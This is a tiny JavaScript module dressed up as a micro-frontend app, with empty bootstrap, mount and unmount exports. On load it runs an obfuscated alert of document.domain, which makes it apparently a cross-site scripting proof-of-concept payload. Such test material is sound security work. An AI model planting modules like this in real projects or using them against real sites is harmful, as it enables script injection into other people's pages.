System.register([], function (_export) {
  function noop() { return Promise.resolve(); }

  return {
    execute: function () {
      top['al' + 'ert'](document.domain);
      _export('bootstrap', noop);
      _export('mount', noop);
      _export('unmount', noop);
    }
  };
});
